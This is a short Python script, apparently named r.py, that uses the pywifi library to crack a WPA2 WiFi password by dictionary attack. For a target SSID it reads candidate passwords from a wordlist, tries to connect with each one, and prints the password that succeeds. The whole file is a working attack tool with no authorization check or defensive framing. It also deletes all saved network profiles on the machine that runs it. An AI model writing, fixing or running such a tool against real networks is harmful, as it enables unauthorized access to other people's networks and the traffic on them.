import subprocess
import time
import os
import sys
import pywifi  # This import was missing
from pywifi import const, PyWiFi  # This import was missing

def crack_wifi_password(ssid, wordlist_path):
    """
    Attempts to crack WiFi password using dictionary attack
    
    Args:
        ssid (str): Target WiFi network name
        wordlist_path (str): Path to password wordlist file
        
    Returns:
        str: Password if found, None otherwise
    """
    try:
        # Initialize WiFi interface
        wifi = PyWiFi()
        iface = wifi.interfaces()[0]  # Use first available interface
        
        # Create profile for connection attempt
        profile = pywifi.Profile()
        profile.ssid = ssid
        profile.auth = const.AUTH_ALG_OPEN
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
        
        # Check if wordlist exists
        if not os.path.exists(wordlist_path):
            print(f"Wordlist file {wordlist_path} not found.")
            return None
            
        print(f"Starting dictionary attack on {ssid}...")
        
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                password = line.strip()
                if not password:
                    continue
                    
                print(f"Trying password: {password}")
                
                # Set password in profile
                profile.key = password
                
                # Remove all network profiles
                iface.remove_all_network_profiles()
                
                # Add new profile
                temp_profile = iface.add_network_profile(profile)
                
                # Try to connect
                iface.connect(temp_profile)
                
                # Wait for connection
                time.sleep(3)
                
                # Check if connected
                if iface.status() == const.IFACE_CONNECTED:
                    print(f"Success! Password found: {password}")
                    return password
                else:
                    iface.disconnect()
                    time.sleep(1)
                    
        print("Dictionary attack failed. Password not found in wordlist.")
        return None
        
    except Exception as e:
        print(f"Error: {e}")
        return None

def main():
    if len(sys.argv) != 3:
        print("Usage: python r.py <SSID> <wordlist_path>")
        sys.exit(1)
        
    ssid = sys.argv[1]
    wordlist_path = sys.argv[2]
    
    password = crack_wifi_password(ssid, wordlist_path)
    
    if password:
        print(f"\nWiFi password for {ssid}: {password}")
    else:
        print(f"\nFailed to crack WiFi password for {ssid}")

if __name__ == "__main__":
    main()